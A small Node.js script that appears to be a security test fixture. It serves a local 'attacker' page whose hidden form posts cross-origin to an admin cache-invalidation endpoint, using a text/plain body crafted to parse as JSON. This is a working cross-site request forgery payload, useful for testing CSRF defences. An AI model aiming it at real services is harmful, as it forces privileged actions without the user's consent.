import { createServer } from "node:http";

const targetUrl =
  process.env.ATTACKER_TARGET_URL ?? "http://127.0.0.1:8916/api/admin/cache/invalidate";
const port = Number(process.env.ATTACKER_PORT ?? "8921");

const page = `<!doctype html>
<html lang="en">
  <head><title>Cross-origin form</title></head>
  <body>
    <h1>Cross-origin form</h1>
    <form
      action="${targetUrl}"
      method="post"
      enctype="text/plain"
    >
      <input name='{"tag":"console-status","x":"' value='"}' />
      <button type="submit">Submit cross-origin form</button>
    </form>
  </body>
</html>`;

createServer((_request, response) => {
  response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
  response.end(page);
}).listen(port, "127.0.0.1");
